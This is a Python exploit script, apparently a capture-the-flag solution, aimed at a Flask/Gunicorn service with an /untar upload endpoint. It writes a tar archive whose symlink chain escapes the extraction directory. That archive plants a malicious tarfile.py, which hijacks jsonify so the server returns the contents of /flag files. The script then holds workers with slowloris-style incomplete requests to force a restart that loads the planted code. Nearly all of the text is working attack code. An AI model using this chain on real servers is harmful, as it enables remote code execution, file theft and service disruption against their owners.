#!/usr/bin/env python3
import argparse
import io
import lzma
import re
import socket
import tarfile
import time
from urllib.parse import urlparse

import requests


def add_symlink(tar, name, target):
    t = tarfile.TarInfo(name)
    t.type = tarfile.SYMTYPE
    t.linkname = target
    t.mtime = t.uid = t.gid = 0
    t.uname = t.gname = ""
    tar.addfile(t)


def add_file(tar, name, data):
    t = tarfile.TarInfo(name)
    t.type = tarfile.REGTYPE
    t.size = len(data)
    t.mtime = t.uid = t.gid = 0
    t.uname = t.gname = ""
    tar.addfile(t, io.BytesIO(data))


def build_payload():
    f = io.BytesIO()

    with tarfile.open(fileobj=f, mode="w", format=tarfile.GNU_FORMAT) as tar:
        # Original gh-149486 chain that passed on remote.
        # Do NOT add uuid.py: it can break Flask/Werkzeug imports on worker boot.
        links = [
            ("", "."),
            ("a/", ".."),
            ("", "dummy"),
            ("", "a"),
            ("b/", ".."),
            ("", "dummy"),
            ("", "a/b"),
        ]

        for name, target in links:
            add_symlink(tar, name, target)

        payload_tar = b"""import sys,glob,builtins
def _flag():
 p=glob.glob('/flag*')
 return builtins.open(p[0]).read() if p else 'NO_FLAG_FILE'
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 def q(*a,**k):
  return j({'flag':_flag()})
 m.jsonify=q
class MockTar:
 def __enter__(self): return self
 def __exit__(self,*a): pass
 def extractall(self,*a,**k): pass
def open(*a,**k): return MockTar()
"""
        add_file(tar, "tarfile.py", payload_tar)

    data = lzma.compress(f.getvalue(), preset=9 | lzma.PRESET_EXTREME)
    print(f"[+] payload tar.xz size = {len(data)} bytes")
    return data


def post_tar(base_url, data, filename="payload.tar", timeout=20):
    url = base_url.rstrip("/") + "/untar"
    files = {"file": (filename, data, "application/x-tar")}
    r = requests.post(url, files=files, timeout=timeout)
    print(f"[+] POST /untar => {r.status_code} {r.text.strip()[:300]}")
    return r


def dummy_tar():
    f = io.BytesIO()
    with tarfile.open(fileobj=f, mode="w:gz") as tar:
        add_file(tar, "dummy.txt", b"dummy")
    return f.getvalue()


def open_blocker(host, port):
    boundary = "x"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        "Content-Type: application/x-tar\r\n"
        "\r\n"
    ).encode()

    # Must be <= Flask MAX_CONTENT_LENGTH=1024, otherwise it becomes 413 instantly.
    content_length = 1000

    s = socket.create_connection((host, port), timeout=5)
    req = (
        "POST /untar HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: slowloris\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {content_length}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
    ).encode()

    s.sendall(req)
    s.sendall(body)  # incomplete body; worker blocks waiting for the rest
    return s


def force_one_restart(base_url, workers=4, wait=38, settle=8):
    u = urlparse(base_url)
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)

    print(f"[+] blocking exactly {workers} worker(s)")
    socks = []
    for i in range(workers):
        try:
            socks.append(open_blocker(host, port))
            print(f"    blocker {i+1}/{workers} opened")
        except Exception as e:
            print(f"    blocker {i+1}/{workers} failed: {e!r}")

    print(f"[+] waiting {wait}s for Gunicorn timeout")
    for i in range(wait, 0, -1):
        print(f"\r    {i:02d}s remaining", end="")
        time.sleep(1)
    print()

    print("[+] closing blockers so new workers do not get killed in waves")
    for s in socks:
        try:
            s.close()
        except Exception:
            pass

    print(f"[+] letting Gunicorn settle for {settle}s")
    time.sleep(settle)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--skip-upload", action="store_true")
    ap.add_argument("--workers", type=int, default=4)
    ap.add_argument("--wait", type=int, default=38)
    ap.add_argument("--settle", type=int, default=8)
    ap.add_argument("--tries", type=int, default=20)
    args = ap.parse_args()

    if not args.skip_upload:
        r = post_tar(args.base_url, build_payload(), "payload.tar")
        if r.status_code != 200:
            print("[-] upload failed; stop")
            return

    force_one_restart(args.base_url, args.workers, args.wait, args.settle)

    d = dummy_tar()
    print("[+] triggering patched jsonify")
    for i in range(1, args.tries + 1):
        try:
            r = post_tar(args.base_url, d, "dummy.tar", timeout=20)
            txt = r.text.strip()
            print(f"    try {i}/{args.tries}: {txt[:300]}")
            if "flag" in txt or re.search(r"[A-Z0-9_-]+\\{", txt):
                print("[+] flag-like response above")
                return
        except Exception as e:
            print(f"    try {i}/{args.tries}: {e!r}")
        time.sleep(2)

    print("[-] no flag yet. Use a clean instance/port if this one was poisoned by uuid.py.")


if __name__ == "__main__":
    main()
